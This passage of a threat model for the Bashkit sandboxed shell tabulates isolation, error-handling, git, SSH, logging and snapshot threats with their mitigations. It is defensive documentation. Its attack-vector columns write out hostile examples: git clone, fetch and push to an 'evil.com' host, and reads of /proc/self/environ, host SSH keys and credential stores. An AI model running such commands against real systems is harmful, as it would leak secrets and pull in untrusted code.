| TM-ISO-015 | Concurrent FS leakage | Race condition leaks files between parallel sessions | Separate `Arc<FileSystem>` per instance | **MITIGATED** |
| TM-ISO-016 | Snapshot/restore side effects | `restore_shell_state()` affects other sessions | Snapshot is per-instance, no shared state | **MITIGATED** |
| TM-ISO-017 | Adversarial variable probing | Script enumerates common secret var names | Default-empty env, no host env inheritance | **MITIGATED** |
| TM-ISO-018 | /proc /sys probing | Script reads `/proc/self/environ` etc. | /proc and /etc are synthetic rootfs files built from session config; synthetic passwd has no root line, so `root:x:0:0` means a host leak | **MITIGATED** |
| TM-ISO-019 | jq cross-session env | `jq 'env.X'` sees other session's vars | jaq reads from injected global, not `std::env` | **MITIGATED** |
| TM-ISO-020 | Subshell mutation leakage | Subshell vars leak to parent or sibling sessions | Snapshot/restore in subshell + per-instance state | **MITIGATED** |

| TM-ISO-005 | Session-level cumulative counter bypass | Repeated `exec()` calls each reset `ExecutionCounters`, giving unbounded aggregate resources | `SessionLimits` (`limits.rs`) caps cumulative commands and `exec()` call count across the lifetime of a `Bash` instance; counters are preserved across `reset_transient_state()` | **MITIGATED** |
| TM-ISO-006 | No per-instance variable/memory budget | Unbounded `HashMap` growth in variables, arrays, functions or their definition filenames exhausts process memory | `MemoryLimits` (`limits.rs`) caps `max_variable_count`, `max_total_variable_bytes`, `max_array_entries`, `max_function_count`, and `max_function_body_bytes` per instance. The function byte cap includes definition filenames and metadata keys, conservatively charged per function before insertion; source frames/definitions share `Arc<str>` filename storage. Filename maps live in `ScopedState`, so forks and subshell rollback follow function state. Redefinition replaces the old charge; unset drops metadata and refunds bytes/count. Functions and admitted metadata persist across exec calls; shell-state restore replaces functions and discards old filenames (not serialized). Byte admission failure returns a resource-limit error; the established function-count silent skip remains. Regressions: `function_metadata_security_tests`, `function_metadata_shares_storage_and_drops_with_functions` | **MITIGATED** |
| TM-ISO-021 | EXIT trap leaks across `exec()` calls | EXIT trap set in one `exec()` fires in subsequent `exec()` calls on same Bash instance | `reset_transient_state()` clears `traps` at the start of every `exec()` | **MITIGATED** |
| TM-ISO-022 | `$?` leaks across `exec()` calls | Exit code from one `exec()` visible as `$?` in next `exec()` instead of resetting to 0 | `reset_transient_state()` zeroes `last_exit_code` at the start of every `exec()` | **MITIGATED** |
| TM-ISO-023 | `set -e` leaks across `exec()` calls | `set` options (`-e`, `-x`, etc.) persist across `exec()` calls, causing unexpected abort behavior | `reset_transient_state()` clears `SET_OPTION_VARS` | **FIXED** |
| TM-ISO-024 | `$?` leaks into VFS subprocess | Parent `last_exit_code` visible inside VFS script subprocess, causing false `set -e` failures | `execute_script_content()` sets `last_exit_code = 0`, clears `nounset_error`, and clears `traps` for the child | **MITIGATED** |
| TM-ISO-025 | Wrapper rebuild silently drops or restores revoked capabilities | A binding's `reset()` or fresh-execution path rebuilds `Bash` without limits, policy files, callbacks, network policy, or other host configuration, or replays an explicitly revoked mount, changing the sandbox contract after the first call | The canonical capability manifest requires executable evidence for every supported surface cell. NAPI `SharedState` retains constructor `files`, and `build_bash_from_state` is the single rebuild path used by construction and reset. Host mutations applied *after* construction are recorded on the same path: NAPI `runtime_env`/`runtime_mounts` and the Python equivalents replay `set_env()` and runtime mounts on every rebuild. Runtime mount replay keys use the VFS-normalized mount point, so `unmount()` retracts the record even when mount and unmount callers use equivalent paths containing `.` or `..`; a rebuild cannot resurrect the removed mount. Script-set env is not recorded, so `reset()` still discards it. Regressions: `Bash: reset restores configured files`, `Bash: reset preserves setEnv values`, `Bash: reset preserves a runtime FileSystem mount`, `Bash: unmount retracts the replay, so reset does not resurrect it`, `Bash: unmount retracts an equivalent normalized mount path`, `test_reset_preserves_set_env`, `test_unmount_retracts_replay`, `test_unmount_retracts_equivalent_normalized_mount_path` | **MITIGATED** |
| TM-ISO-026 | Shared ToolRegistry leaks tenant identity or traces across requests/runtimes | One immutable registry and callback set may serve concurrent tenants through shell, Python, and TypeScript; registry-global mutable request state would cross-contaminate authorization and telemetry | `ToolCallRequest` carries tenant + a fresh bounded trace through `ExecutionExtensions`; runtime bridges expose it through the core `RuntimeCallContext` task-local only for the current run; callbacks receive owned `ToolArgs` context; no tenant value is stored in the registry (`bashkit-scripted-tool/src/tool_registry.rs`) | **MITIGATED** |
| TM-ISO-029 | Browser WASM task wakeups cross caller async contexts | wasm-bindgen's shared wakeup queue resumes two instances in the first caller's context, so a host callback can observe another request's AsyncLocalStorage identity | Each execution registers a promise mailbox in its caller's context and launches its host functions there concurrently; native execution capabilities revoke dispatch and the JS AbortSignal ends host I/O. No Node-only imports. Regression: `WASM host callbacks keep independent caller async contexts` | **MITIGATED** |
| TM-ISO-027 | Request-owned execution authority or retained facility handles survive completion | A retained runtime, transport, callback, budget, extension, or custom-builtin VFS handle emits late output, charges a reused request, or accesses facilities after completion/cancellation | One `ExecutionBudget` and one capability lease are created before initialization and closed/revoked on every exit. The budget gates work and async results; `ExecutionCapability<T>`, scoped VFS and HTTP clients, host-call brokers, and `ToolArgs` context gate retained facilities. Cleanup is bounded/idempotent and reports only sanitized counts. `BuiltinRegistry::insert_trusted` explicitly models the intentional unscoped host escape hatch. Shared lifecycle evidence is defined in [Request Execution Lifecycle](request-lifecycle.md); Rust and Python capability regressions cover late/cross-request/cancellation use and cleanup failure. The Node binding enforces the same revocation for custom builtins from JS, where the timeout is observed twice over one duration (native deadline plus a `setTimeout` mirror that aborts `BuiltinContext.signal`): whichever side wins, the result is exit 124 and the signal aborts, so a builtin outliving the deadline cannot keep a `ctx.fetch()` request open past completion. Both orders are pinned in `custom-builtin-cancel.spec.ts`. | **MITIGATED** |
| TM-ISO-028 | Process substitution data shared through the VFS | Tenants sharing one filesystem read or clobber each other's `<(cmd)` output, or plant `/dev/fd/63` for a victim to consume | `/dev/fd/N` (N >= 3) is a per-interpreter fd namespace (`ProcSubFs` wraps each shell's VFS view): open substitutions are served from memory, closed ones are "No such file or directory", and no such path reaches the shared filesystem. Regressions: `process_substitution_fd_tests` (`substitution_never_reaches_shared_filesystem`, `second_interpreter_does_not_see_first_ones_fd`, `concurrent_interpreters_keep_their_own_fd_63`), `fs::proc_sub_fds::tests` | **MITIGATED** |
| TM-ISO-030 | Forked background job or coproc inherits later execution extensions | `fork_for_job()` aliased the parent interpreter's `Arc<StdMutex<Option<ExecutionExtensions>>>`, letting a forked job or coproc observe a subsequent `exec()`'s per-request extensions | `fork_for_job()` snapshots the originating execution's `ExecutionExtensions` into an isolated `Arc<StdMutex<_>>` bound to the originating `ExecutionScope`, so later executions cannot be hijacked. Regression: `execution_capability_tests::background_job_cannot_inherit_later_execution_extensions` | **MITIGATED** |

**TM-ISO-004**: Fixed, see table; env wiring in `builtins/jq/compat.rs` and `builtins/jq/mod.rs`.

**TM-ISO-005**: counters reset per `exec()`, so a tenant splitting work across many calls got
unlimited aggregate resources. Fixed by `SessionLimits` (see table); issue #655.

**TM-ISO-006**: unbounded `HashMap` growth (`variables`, `arrays`, `assoc_arrays`, `functions`)
could OOM the process. Fixed by `MemoryLimits` (see table); issue #656.

**TM-ISO-028**: process substitution used to write `<(cmd)` output to `/dev/fd/proc_sub_N` in the
VFS, a path any interpreter mounted on the same filesystem could read or overwrite (and a global
counter leaked cross-session ordering). Now `/dev/fd/N` (N >= 3) is answered per interpreter by
`ProcSubFs` (`fs/proc_sub_fds.rs`), which wraps that shell's VFS view and never forwards such a path
to the shared filesystem.

**Current Risk**: MEDIUM - aggregate same-process availability remains partial (TM-ISO-003),
including the accepted Python worker hold (TM-PY-039). TypeScript VM admission
prevents unbounded native VM threads and Tokio-worker starvation (TM-TS-028).

**Implementation**: each session is a separate `Bash::builder()` instance with its own
`Arc<InMemoryFs>` and limits, no shared mutable state (TM-ISO-001 through TM-ISO-020).

---

### 7. Internal Error Handling

#### 7.1 Panic Recovery

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-INT-001 | Builtin panic crash | Invalid input triggers panic in builtin | `catch_unwind` wrapper on all builtins | **MITIGATED** |
| TM-INT-002 | Panic info leak | Panic message reveals sensitive data | Sanitized error messages (no panic details) | **MITIGATED** |
| TM-INT-003 | Date format panic | Invalid strftime format causes chrono panic | Pre-validation with `StrftimeItems` | **MITIGATED** |
| TM-INT-007 | Binary stream corruption | String-first pipelines rewrote non-UTF-8 bytes through a Latin-1 surrogate and could lose NUL/high bytes across builtins, redirects, callbacks, or bindings | `StreamData` keeps bytes authoritative through stdin, pipelines, redirects, results, callbacks, and native bindings; binary differential/regression tests cover `base64 -d \| head -c \| cat`, mixed UTF-8/bytes, limits, and redirects | **MITIGATED** |
| TM-INT-008 | Panic crosses the C ABI boundary | Rust unwind enters a foreign runtime or exposes panic details | Every exported C operation uses `catch_unwind`; fallible calls return a generic, capped `BASHKIT_INTERNAL_ERROR` | **MITIGATED** |
| TM-INT-009 | Binary output bypasses resource limits | Byte-native output or callbacks count characters instead of bytes, allowing invalid UTF-8 to exceed configured caps | Accumulation and streaming callbacks truncate `StreamData` by exact byte length before delivery; regression tests assert binary output-limit behavior | **MITIGATED** |
| TM-INT-010 | Invalid UTF-8 line input panics the interpreter | `read` or `select` finds a newline in lossy text, then applies that expanded replacement-character offset to raw pipeline bytes | Line consumers find and split newlines in the authoritative byte buffer, then lossily decode only the consumed shell-text line; binary regressions cover both paths | **MITIGATED** |
| TM-INT-011 | Command resolver panic crash | Attacker-controlled unresolved command names trigger a panic in embedder resolver code | `catch_unwind` around `CommandResolver::resolve`; sanitized shell error | **MITIGATED** |
| TM-INT-012 | C runtime callbacks outlive execution or reenter a locked interpreter | Delayed foreign replies target a later request; callbacks block on their own handle or expose borrowed storage | Owned call handles, copied bounded JSON, one-shot responses and revocable execution leases reject late replies; blocking callback reentry and concurrent calls on callback-enabled handles return BUSY. Hosts must keep code/user_data alive, free each call once, and never race destructors or unwind through C. Tests: `crates/bashkit-capi/tests/runtime_functions.rs` | **MITIGATED** |
| TM-INT-013 | Interop FFI type confusion, invalid pointer/length UB, or C ABI unwind | Untrusted JS `External` passed to `FileSystem.fromExternal()`, oversized or misaligned FFI slices/pointers, or Rust panic unwinding across `bashkit::interop::fs` `extern "C"` callbacks | Node N-API filesystem `External`s are tagged with `BASHKIT_FS_ABI_NAPI_TYPE_TAG` via `napi_type_tag_object` / `napi_check_object_type_tag`; Python `from_capsule` checks pointer alignment; `interop::fs` validates alignment and `<= isize::MAX` slice lengths, ties borrowed slice lifetimes to their descriptor, frees partial dir-entry buffers on error, reads the fields of the larger filesystem table only behind its mark, and wraps every exported `extern "C"` entrypoint in `catch_unwind`. Regressions: `interop::fs::tests::rejects_oversized_slice_lengths_and_misaligned_pointers`, `vfs.spec.ts` | **MITIGATED** |
| TM-INT-014 | Java callback or guest trap leaves the instance mid-call | A Java hook, command or `HttpTransport` throws or returns `null`, or Bashkit traps (panic, stack exhaustion), and the failure unwinds through the Wasm instance | Callback failures become a cancel or a transport error; a hook's exception reaches the script only as the fixed reason `hook failed` (logged on the host), and a command's only as `name: command failed`; an undecodable hook request cancels its event; a missing transport answers `denied`. Anything still unwinding, every trap, and any failed read or write of guest memory marks the `Bash` aborted (flag set before the panic text is read) so later calls throw `IllegalStateException`; the guest also refuses calls after a trap by itself, whatever the host does (`HookTest`, `CommandTest.aFailureShowsNoDetails`, `NetworkTest.brokenTransportsFailTheRequest`, `NetworkTest.missingTransportDeniesWithAStableMessage`, `BashTest.aTrapAbortsTheShell`) | **MITIGATED** |
| TM-INT-015 | Add-on command handle type confusion, or a failure that crosses two copies of bashkit | A value that is no command handle passed in `commands`, a handle of another interface version, a panic in the add-on, or a call that arrives after the command ended | Python accepts only a capsule named `bashkit.Command.v1`, Node only an `External` with `BASHKIT_COMMAND_ABI_NAPI_TYPE_TAG`. `interop::command` checks version, pointers and lengths, wraps every `extern "C"` entry point in `catch_unwind`, frees memory on the side that allocated it, and answers calls after the end of a command with `Cancelled`. An add-on starts with the budget that the host has left and reports its work and memory every 50 ms, so a loop inside of it ends at the limits of the shell. What it starts (`CommandShell`) runs in the host's shell, under its limits and recursion depth. An add-on is host code: the checks are for shape, not for intent. Tests: `command_interop.rs`, `test_add_on_commands.py`, `interop.spec.mts` | **MITIGATED** |

**Current Risk**: LOW. Implementation: `interpreter/mod.rs` wraps every builtin call in
`AssertUnwindSafe(..).catch_unwind()` (TM-INT-001) and converts panics to the sanitized
`bash: <name>: builtin failed unexpectedly` error, never exposing panic details (TM-INT-002).
`analyze()` calls the same argument parsers outside of a builtin, in the host's process, so it has
its own `catch_unwind` and returns an internal error, which denies the script
(`analysis_differential_tests::unfinished_options_do_not_panic`).
Last-chance command resolution applies the same boundary around embedder resolver code
before builtin dispatch (TM-INT-011).

**Date Format Validation** (TM-INT-003): `builtins/date.rs::validate_format()` pre-validates
strftime formats via `StrftimeItems`, rejecting `Item::Error` before `chrono::format()` can panic.

#### 7.2 Error Message Safety

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-INT-004 | Path leak in errors | Error shows real filesystem paths | Virtual paths only in messages | **MITIGATED** |
| TM-INT-005 | Memory addr in errors | Debug output shows addresses | Display impl hides addresses | **MITIGATED** |
| TM-INT-006 | Stack trace exposure | Panic unwinds show call stack | `catch_unwind` prevents propagation | **MITIGATED** |

**Error Type Design**: `error.rs`
- All error messages are designed for end-user display
- `Internal` error variant for unexpected failures (never includes panic details)
- Error types implement Display without exposing internals

---

### 8. Git Security

`git` is the crate `bashkit-git` in `contrib/git`: git's own repository format on
the virtual filesystem, with HTTP(S) through the shell's client. Repositories and
servers are untrusted. See [The git Command](../integrations/git-command.md).

#### 8.1 Host and Network Access

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-GIT-001 | Unauthorized clone | `git clone https://evil.com/repo` | Every request goes through the shell's `HttpClient`, with its allowlist and private address checks | **MITIGATED** |
| TM-GIT-002 | Host identity leak | Commit reveals the name or email of the host's user | Identity comes from the script or `Git::author`, else it is an error | **MITIGATED** |
| TM-GIT-003 | Host git config access | Read ~/.gitconfig | All files through the VFS; `$HOME` is the shell's | **MITIGATED** |
| TM-GIT-004 | Credential theft | Read the host's credential store | Same. Hosts add secrets with credential injection, outside the script's reach | **MITIGATED** |
| TM-GIT-005 | Repository escape | `git clone` outside VFS | All paths in VFS | **MITIGATED** |
| TM-GIT-010 | Push to unauthorized remote | `git push https://evil.com` | As TM-GIT-001 | **MITIGATED** |
| TM-GIT-011 | Fetch from unauthorized remote | `git fetch https://evil.com` | As TM-GIT-001; also for each redirect | **MITIGATED** |
| TM-GIT-012 | SSH key access | Use host SSH keys | No SSH transport | **MITIGATED** |
| TM-GIT-013 | Git protocol bypass | `git://`, `ext::` | No other transports; `ext::` is refused | **MITIGATED** |
| TM-GIT-024 | A password goes to another server | A redirect to a host of the attacker | Passwords and cookies are dropped when scheme, host or port change. Test: `contrib/git/tests/http.rs::passwords_and_redirects` | **MITIGATED** |
| TM-GIT-027 | Host git runs what a script left | A script with a writable mount of a host repository sets `.git/hooks/*` or `core.fsmonitor` in `.git/config`; git on the host runs it later | A writable mount gives these files away, with or without this command. Guides say to give untrusted scripts a clone of their own, or a read-only mount | **CALLER RISK** |

#### 8.2 Resources

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-GIT-006 | Large repo clone | Clone huge repository | `HttpLimits::max_response_bytes`, FS limits, timeout | **MITIGATED** |
| TM-GIT-007 | Many git objects | Create millions of git objects | `max_file_count` FS limit | **MITIGATED** |
| TM-GIT-008 | Deep history | Very long commit history | Every commit read is a step of the work budget; output limit | **MITIGATED** |
| TM-GIT-009 | Large pack files | Huge .git/objects/pack | `max_file_size` FS limit; packs are read in parts | **MITIGATED** |
| TM-GIT-017 | Compression bomb | An object or a chain of deltas that unfolds to gigabytes | The size is known from the header and checked against `max_object_bytes` first, inflating stops there, chains are bounded, and all kept bytes are leased. Test: `contrib/git/tests/hostile.rs::sizes_that_lie` | **MITIGATED** |
| TM-GIT-019 | Pattern blowup | `.gitignore` with many `*`, regular expressions | Linear memory and at most pattern times text steps; the `regex` crate | **MITIGATED** |
| TM-GIT-025 | Work without end | A tree that contains itself many times over, a large diff | Every loop over repository data charges work, notices the deadline and yields to other tenants. Tests: `contrib/git/tests/limits.rs`, `contrib/git/tests/hostile.rs::a_tree_that_unfolds_forever` | **MITIGATED** |
| TM-GIT-026 | Output blowup by a format | `%<(2000000000)` and the like | A cap on the cells that a format pads. Test: `contrib/git/tests/hostile.rs::patterns_and_formats_that_explode` | **MITIGATED** |

#### 8.3 Repository Contents

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-GIT-014 | Ref name injection | `git branch ../../config` writes `.git/config` | `refs.rs::valid_name` before a name becomes a path | **MITIGATED** |
| TM-GIT-015 | Terminal escapes in names and messages | `git log` of a commit with escapes | As real git prints them: messages raw, paths quoted. Text of servers is cleaned. See TM-INJ-008 | **CALLER RISK** |
| TM-GIT-016 | Destruction of a real repository | A command that is cut off by a limit while it writes | Files are written aside and renamed, objects before references. Tests: `contrib/git/tests/limits.rs::cut_off_anywhere_it_leaves_a_sound_repository`, and the verifier runs real `git fsck` on what this command wrote. Up to 0.26.0 the old builtin wrote its own format into real repositories | **MITIGATED** |
| TM-GIT-018 | Forged pack from a server | Wrong checksum, wrong names, missing bases | The whole pack is checked before a reference points to it, and names are computed here | **MITIGATED** |
| TM-GIT-020 | Ref names of a remote that leave the directory | A server advertises `refs/heads/../../config` | Same check as TM-GIT-014. Test: `contrib/git/tests/hostile.rs::names_of_references_stay_inside` | **MITIGATED** |
| TM-GIT-021 | SHA-1 collision | Two objects of one name | `sha1-checked` detects the known attacks, as git does | **MITIGATED** |
| TM-GIT-022 | Files outside of the working tree | Entries `..`, `.git`, `.GIT`, `git~1`, or a file below a symbolic link; the same in patches and in the index | `index.rs::safe_path` for every entry; writes never pass through a link. Tests: `contrib/git/tests/hostile.rs::names_that_lead_out_of_the_tree`, `links_are_not_a_way_out`, `patches_stay_inside` | **MITIGATED** |
| TM-GIT-023 | Malformed answers of a server | Lengths that lie | Lengths are checked against what arrived; nothing is allocated from one | **MITIGATED** |

Hooks, aliases, editors and credential helpers that a repository names run as
commands of the shell, in the sandbox. A clone brings no hooks.

**Current Risk**: LOW

---

### 8.5 SSH Security

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-SSH-001 | Unauthorized host access | Connect to arbitrary hosts | Host allowlist (default-deny) | **MITIGATED** |
| TM-SSH-002 | Credential leakage | Read host `~/.ssh/` keys | Keys from VFS only | **MITIGATED** |
| TM-SSH-003 | Session exhaustion | Open many concurrent sessions | Max concurrent sessions limit | **MITIGATED** |
| TM-SSH-004 | OOM via large response | Server sends huge output | Streaming size limit | **MITIGATED** |
| TM-SSH-005 | Connection hang | Server never responds, or a remote command hangs | `SshConfig::timeout` bounds connect, handshake and authentication; the `exec` deadline drops the session of a running command, and the optional `SshConfig::idle_timeout` bounds its silence when that deadline is disabled. A lost connection exits 255, never 0. Tests: `russh_transport::*` in `ssh_builtin_tests` | **MITIGATED** |
| TM-SSH-006 | MITM via unverified host key | Attacker intercepts SSH connection | Strict host key checking (default: on) | **MITIGATED** |
| TM-SSH-007 | Non-standard port access | Connect to services on unexpected ports | Port allowlist | **MITIGATED** |
| TM-SSH-008 | Remote command injection | Inject via remote path in SCP | Shell-escape remote paths | **MITIGATED** |

**TM-SSH-006**: The `RusshHandler` verifies server host keys against trusted keys configured via
`SshConfig::trusted_host_key()`. When `strict_host_key_checking` is enabled (default), connections
to hosts without a matching trusted key are rejected. When disabled, the default transport emits
a warning to stderr. Custom handlers must accept the configured pins before receiving operations
in strict mode. Bashkit trusts those handlers to enforce the pins on each SSH connection before
authentication, including rejecting certificates.

Since russh 0.63 the `check_server_key` callback receives a `PublicKeyOrCertificate`, so a server
may present a CA-signed host *certificate* rather than a raw key. Bashkit has no CA trust store,
so in strict mode a certificate is always rejected — including when the public key it wraps is
itself a configured trusted key. Matching the embedded key would extend trust on the strength of a
signature chain that was never validated and would ignore the certificate's validity window,
principals and critical options. Configuring the host's public key directly stays the supported
path (see L-SSH-001 in [limitations.md](../operations/limitations.md)). Non-strict mode is unchanged: it
accepts anything, certificates included, after warning.

---

### 9. Logging Security

Bashkit provides optional structured logging via the `logging` feature. This section documents
security threats related to logging and their mitigations.

#### 9.1 Sensitive Data Leakage

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-LOG-001 | Secrets in logs | Log env vars containing passwords/tokens | LogConfig redaction | **MITIGATED** |
| TM-LOG-002 | Script content leak | Log full scripts containing embedded secrets | Script content disabled by default | **MITIGATED** |
| TM-LOG-003 | URL credential leak | Log URLs with `user:pass@host` | URL credential redaction | **MITIGATED** |
| TM-LOG-004 | API key detection | Log values that look like API keys/JWTs | Entropy-based detection | **MITIGATED** |

**Current Risk**: LOW. Implementation: `LogConfig` (`logging_impl.rs`) redacts by default,
`should_redact_env()` matches PASSWORD/SECRET/TOKEN/KEY-style names, `redact_url()` strips
`user:pass@` to `[REDACTED]@`, `redact_value()` detects API-key/JWT shapes by entropy.

**Caller Warning**: `LogConfig::unsafe_disable_redaction()` / `unsafe_log_scripts()` may
expose sensitive data in logs.

#### 9.2 Log Injection

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-LOG-005 | Newline injection | Script contains `\n[ERROR] fake` | Newline escaping | **MITIGATED** |
| TM-LOG-006 | Control char injection | ANSI escape sequences in logs | Control char filtering | **MITIGATED** |

**Current Risk**: LOW. Implementation: `logging::sanitize_for_log()` escapes newlines
(preventing fake log entries, TM-LOG-005) and filters control chars (TM-LOG-006).

#### 9.3 Log Volume Attacks

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-LOG-007 | Log flooding | Script generates excessive output → many logs | Value truncation | **MITIGATED** |
| TM-LOG-008 | Large value DoS | Log very long strings | `max_value_length` limit (200) | **MITIGATED** |

**Current Risk**: LOW. Implementation: `LogConfig::truncate()` caps values at
`max_value_length` (TM-LOG-008).

#### 9.4 Logging Security Configuration

**Secure Defaults** (TM-LOG-001 to TM-LOG-008): `LogConfig::new()`, `redact_sensitive: true`,
`log_script_content: false`, `log_file_contents: false`, `max_value_length: 200`. Custom
patterns via `.redact_env("MY_CUSTOM_SECRET")`.

### 9.5 Snapshot Security

| ID | Threat | Attack | Mitigation | Status |
|----|--------|--------|------------|--------|
| TM-SNAP-001 | Snapshot forgery via public tag | Attacker computes valid SHA-256 digest using public `BKSNAP01` tag | Document limitation; add keyed HMAC API (`to_bytes_keyed`/`from_bytes_keyed`) | **MITIGATED** |
| TM-SNAP-002 | Object store poisoning | Attacker controlling the host's object store substitutes a different blob under a referenced object ID | Every object is verified against its content hash on load (`Encoded::from_storage`); the graph is a Merkle tree, so a keyed commit authenticates everything it reaches | **MITIGATED** |
| TM-SNAP-003 | Hash algorithm agility | SHA-256 weakens, or a snapshot claims an algorithm the reader does not implement | Algorithm ID recorded in the container header and rejected when unknown; ID changes do not require a framing break | **MITIGATED** |
| TM-SNAP-004 | Chunk or decompression bomb | A small snapshot expands into an unbounded allocation during checkout | Per-object decompression is capped; live filesystem file-size and total-byte limits are enforced before chunk materialization or mutation | **MITIGATED** |
| TM-SNAP-005 | Malformed object graph | Cyclic or self-referencing parents, absurd declared entry counts, or a chunk served where a tree is expected | Kind tags checked against the kind expected from context; declared counts bounded before allocation; ancestry walks track visited commits and cap iterations | **MITIGATED** |
| TM-SNAP-006 | Capability mismatch on restore | State captured with tools, features, or a filesystem backend the restoring instance lacks is restored into it silently | Capability fingerprint recorded per commit; `CheckoutPolicy::Superset` by default, so a restore into an environment missing any recorded capability fails; state-evidence checks fire regardless of policy | **MITIGATED** |

**`from_bytes`** uses `SHA-256(BKSNAP01 || payload)` where the tag is a public constant.
This detects accidental corruption but **does NOT prevent intentional forgery**. Any caller
with source code access can forge valid snapshots.

**`from_bytes_keyed`** uses `HMAC-SHA256(secret_key, payload)` with a caller-provided key.
Use this when snapshots cross trust boundaries (network transfer, shared storage, untrusted
input). The keyed API was added in response to issue #1167.

**Content addressing changes what the digest has to carry.** In the v2 object graph every
object is named by `SHA-256(kind || payload)` and re-verified on load, so a commit ID
transitively authenticates the shell state, the tree, and every file chunk beneath it.
Sealing the container therefore only needs to protect the root. The unkeyed digest remains
forgeable exactly as TM-SNAP-001 describes, a caller who needs a real trust boundary still
has to use the keyed API, which now covers the whole graph rather than one flat payload.

**Capability gating is a safety check, not an authorization boundary.** The fingerprint
proves the producing environment matches the restoring one; it cannot prove a restored
session will behave. `CheckoutPolicy::Force` deliberately bypasses it, and a snapshot taken
before a tool existed carries no record of that tool. Where captured state provably requires
a feature, the state itself is checked instead, a VFS holding SQLite databases is refused on
a build without the `sqlite` feature under every policy.

See [Snapshot History and Deltas](../foundations/snapshot-history.md) for the object model
and version rules these threats apply to.

### 10. Builtin-Specific Threat Coverage

This section documents the security assessment of builtins that do not have individual
TM entries because their risk is fully covered by existing controls or is inherently low.

#### 10.1 Pure Computation Builtins (No Additional Risk)

These builtins operate on in-memory data with no resource access beyond what the
interpreter already controls. Their risk is bounded by existing limits (input size,
command count, timeout, `catch_unwind`).

| Builtin | Function | Why Low Risk |
|---------|----------|-------------|
| `base64` | Encode/decode base64 | Pure byte transformation; output bounded by input size |
| `md5sum`, `sha1sum`, `sha256sum` | Compute checksums | Hash computation on VFS file data; O(n) CPU, bounded by `max_file_size`, or by `max_aggregate_input_bytes` for files read in parts |
| `verify` | Compute/verify file hashes | Same as checksum builtins; reads VFS files only |
| `iconv` | Encoding conversion | Pure byte transformation (code pages via `encoding_rs` static tables, malformed input reported, never panics: exhaustive byte tests); output growth (up to 2x for UTF-16) charged to the shared execution budget; `-o` writes through the VFS only after the whole input converted |
| `hextools` (`od`, `xxd`, `hexdump`) | Byte-level inspection | Format VFS file bytes as hex/octal; output bounded by input size |
| `semver` | Version string parsing | Pure string comparison; no recursion or resource access |
| `strings` | Extract printable strings | Linear scan of byte data; output bounded by input |
| `fc` | History listing | Lists virtual session history; no re-execution in VFS environment |
| `log` | Structured logging output | Formats message to stdout; reads `LOG_LEVEL`/`LOG_FORMAT` from env (caller-controlled) |
| `parallel` | GNU parallel stub (dry-run only) | Reports planned commands; does not actually execute them in VFS |
| `retry` | Retry stub (dry-run only) | Reports planned retry config; does not actually re-execute in VFS |
| `inspect` (`less`, `file`, `stat`) | File inspection | Reads VFS files; bounded by `max_file_size`; `less` acts as `cat` |

#### 10.2 VFS-Bounded Builtins (Covered by FS Limits)

These builtins read/write VFS files. Their resource consumption is bounded by existing
filesystem limits (`max_file_size`, `max_file_count`, `max_total_bytes`).

| Builtin | Function | Covering Controls |
|---------|----------|-------------------|
| `patch` | Apply unified diffs to VFS files | VFS path normalization (TM-ESC-001), FS limits (TM-DOS-005/006) |
| `zip` | Create BKZIP archives in VFS | FS limits (TM-DOS-005); archive size bounded by `max_file_size` |
| `split` | Split file into pieces | FS limits (TM-DOS-006 `max_file_count`); see TM-DOS-055 |
| `csv` | Parse/query CSV data | Input bounded by `max_file_size`; linear parsing |
| `tomlq` | Query TOML data | Input bounded by `max_file_size`; TOML structure typically shallow |
| `dotenv` | Load .env files | VFS read; variable injection risk covered by TM-INJ-018 |

#### 10.3 Pattern Matching Builtins (Regex/Glob Risk)

| Builtin | Function | Covering Controls |
|---------|----------|-------------------|
| `rg` | Recursive grep (ripgrep-like) | Uses `regex` crate with internal backtrack limits (TM-DOS-025); VFS-only search |
| `glob` | Glob pattern matching | Uses `glob_match`, inherits ExtGlob blowup risk (TM-DOS-031, TM-DOS-054) |

#### 10.4 Builtins with Specific Threat Entries

| Builtin | Threat IDs | Summary |
|---------|------------|---------|
| `yq` | TM-DOS-101 | Structured-input depth/work/output amplification; atomic in-place replacement |
| `template` | TM-DOS-052, TM-DOS-053, TM-INF-020 | Recursive rendering; env var exposure |
| `json` | (covered by serde_json) | Uses serde_json with 128-level recursion limit; no custom parser recursion risk |
| `unzip` | TM-INJ-017 | Path traversal in archive entry names |
| `dotenv` | TM-INJ-018 | Internal variable prefix injection |
| `envsubst` | TM-INF-019 | Env var exposure via substitution (caller risk) |
| `timeout` | (covered by existing limits) | Caps timeout at 300s (`MAX_TIMEOUT_SECONDS`); within execution timeout (TM-DOS-023) |

---

## Vulnerability Summary

This section maps former vulnerability IDs to the new threat ID scheme and tracks status.

### Mitigated (Previously Critical/High)

| Old ID | Threat ID | Vulnerability | Status |
|--------|-----------|---------------|--------|
| V1 | TM-DOS-001 | Large script input | **MITIGATED** via `max_input_bytes` |
| V2 | TM-DOS-002 | Output flooding | **MITIGATED** via command limits |
| V3 | TM-DOS-024 | Parser hang | **MITIGATED** via `parser_timeout` + `max_parser_operations` |
| V4 | TM-DOS-022 | Parser recursion | **MITIGATED** via `max_ast_depth` |
| V5 | TM-DOS-018 | Nested loop multiplication | **MITIGATED** via `max_total_loop_iterations` (1M) |
| V6 | TM-DOS-021 | Command sub parser limit bypass | **MITIGATED** via inherited depth/fuel |
| V7 | TM-DOS-026 | Arithmetic recursion overflow | **MITIGATED** via `MAX_ARITHMETIC_DEPTH` (50) |

### Open (Critical - Blocks Production)

| Threat ID | Vulnerability | Impact | Recommendation |
|-----------|---------------|--------|----------------|
| ~~TM-DOS-029~~ | ~~Arithmetic overflow/panic~~ | ~~Interpreter crash/hang~~ | ~~Use wrapping arithmetic, clamp shift/exponent~~ (**FIXED**) |
| ~~TM-ESC-012~~ | ~~VFS limit bypass via add_file()/restore()~~ | ~~Unlimited VFS writes~~ | `validate_path` + `check_write_limits` on both paths (**FIXED**) |
